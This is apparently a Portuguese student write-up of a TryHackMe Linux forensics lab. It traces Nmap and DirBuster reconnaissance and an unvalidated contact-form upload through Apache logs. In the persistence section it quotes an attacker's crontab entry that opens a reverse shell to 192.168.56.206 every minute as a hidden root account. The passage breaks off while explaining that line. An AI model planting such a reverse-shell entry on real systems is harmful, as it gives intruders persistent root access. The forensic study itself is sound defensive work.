# Laboratório 1 — Auditoria de Logs e Forense em Servidores Linux

**Caso:** ACME Web Design LTD
**Ambiente:** TryHackMe — Linux Server Forensics
**Formador:** Péricles Borges

## Resumo

O servidor web da ACME Web Design foi atacado pelo IP `192.168.56.24`, que
fez reconhecimento com Nmap e DirBuster, encontrou um documento esquecido
a avisar que a página de contacto não validava ficheiros, e explorou essa
falha para enviar um ficheiro malicioso. O atacante deixou persistência
no servidor: uma conta oculta com privilégios de root e uma tarefa
agendada que abre, todos os minutos, uma ligação de volta para a sua
máquina (reverse shell).

---

## Prova 1 — Reconhecimento (Tarefa 2)

> Nota: o ficheiro `access.log` tinha 0 bytes (rotação de logs). Todos os
> registos do ataque estão em `access.log.1`.

**Comando:**
```
cut -d'"' -f6 access.log.1 | sort | uniq -c | sort -rn
```

**Resultado (excerto):**
```
   7310 DirBuster-1.0-RC1 (http://www.owasp.org/index.php/Category:OWASP_DirBuster_Project)
     24 Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)
     19 curl/7.74.0
```

**Leitura:** o DirBuster e o Nmap identificam-se pelo próprio User-Agent.
O DirBuster fez 7310 pedidos (força bruta de pastas e ficheiros) e o Nmap
24 (sondagem de serviços e scripts).

**Comando:**
```
grep -a "Nmap" access.log.1 | cut -d' ' -f1,4 | head -3
```

**Resultado:**
```
192.168.56.24 [20/Apr/2021:09:53:46
192.168.56.24 [20/Apr/2021:09:53:46
192.168.56.24 [20/Apr/2021:09:53:46
```

**Leitura:** o IP `192.168.56.24` iniciou o reconhecimento às **09:53:46 UTC**.

**Comando:**
```
grep -a "Nmap" access.log.1 | cut -d' ' -f7 | sort -u
```

**Resultado:**
```
/
/evox/about
/favicon.ico
/.git/HEAD
/HNAP1
/nmaplowercheck1618912425
/robots.txt
/sdk
```

**Leitura:** o caminho `/nmaplowercheck1618912425` é uma sonda característica
do Nmap (o número é um timestamp Unix correspondente a 20/Apr/2021
09:53:45 UTC, coerente com o início do ataque).

**Comando:**
```
grep -a "DirBuster" access.log.1 | cut -d' ' -f1,4 | head -3
```

**Resultado:**
```
192.168.56.24 [20/Apr/2021:09:55:23
192.168.56.24 [20/Apr/2021:09:55:23
192.168.56.24 [20/Apr/2021:09:55:23
```

**Leitura:** o DirBuster, do mesmo IP, começou às **09:55:23 UTC**, logo a
seguir ao Nmap.

---

## Prova 2 — Por onde entrou (Tarefa 3)

**2.1 — Página de upload:** a página `/contact.php` tem um formulário de
contacto com o campo *Attachment (Optional)*, que permite anexar um
ficheiro ao enviar a mensagem.

**Comando:**
```
grep -a "POST" access.log.1 | cut -d' ' -f1,4,6,7,9
```

**Resultado:**
```
192.168.56.24 [20/Apr/2021:09:53:46 "POST / 200
192.168.56.24 [20/Apr/2021:09:53:46 "POST /sdk 404
192.168.56.24 [20/Apr/2021:09:57:40 "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:45 "POST /contact.php 200
192.168.56.24 [20/Apr/2021:09:59:53 "POST /contact.php 200
```

**Leitura:** o IP `192.168.56.24` fez três POST a `/contact.php` entre as
**09:57:40 e as 09:59:53 UTC**, ou seja, enviou ficheiros pelo formulário
de contacto.

**Comando:**
```
grep -ai "dirbuster" access.log.1 | grep '" 200 ' | cut -d' ' -f7 | sort -u
```

**Resultado (relevante):**
```
/resources/development/2021/docs/SECURITY.md
```

**Comando:**
```
curl http://127.0.0.1/resources/development/2021/docs/SECURITY.md
```

**Resultado:**
```
we have to really got to sort out the contact page theres NO validation
whatsoever. I can't believe we haven't been hacked yet - Fred.
```

**Leitura:** o DirBuster encontrou um documento de desenvolvimento
esquecido no servidor, acessível a qualquer visitante. Foi assinado por
**Fred** e avisa que a página `/contact.php` **não valida nada** do que
recebe. Esta é a falha explorada: minutos depois de o DirBuster encontrar
o aviso (09:55:23), o atacante enviou três ficheiros pela página de
contacto (09:57:40 a 09:59:53), aproveitando exatamente a ausência de
validação já conhecida.

**2.4 — Outros visitantes (curl):**

**Comando:**
```
grep -a "curl" access.log.1 | cut -d' ' -f1,4,7,9
```

**Resultado (excerto):**
```
192.168.56.206 [20/Apr/2021:10:12:01 /products.html 200
192.168.56.206 [20/Apr/2021:10:12:40 /products.html 200
```

**Leitura:** entre vários pedidos de curl a `/products.html`, destaca-se o
IP `192.168.56.206`, às 10:12:01 e 10:12:40 UTC — o mesmo IP para onde
aponta a ligação de persistência encontrada na Prova 3, o que sugere ser
o atacante a confirmar acesso à rede da vítima.

---

## Prova 3 — Como ficou lá dentro (Tarefa 4)

**Comando:**
```
grep -v '^#' /etc/crontab
```

**Resultado:**
```
17 *  * * *  root   cd / && run-parts --report /etc/cron.hourly
25 6  * * *  root   test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6  * * 7  root   test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6  1 * *  root   test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
*  *  * * *  root2  sh -i >& /dev/tcp/192.168.56.206/1234 0>&1
```

**Leitura:** as quatro primeiras linhas são as tarefas normais do sistema,
executadas pela conta `root`. A última é a intrusa:
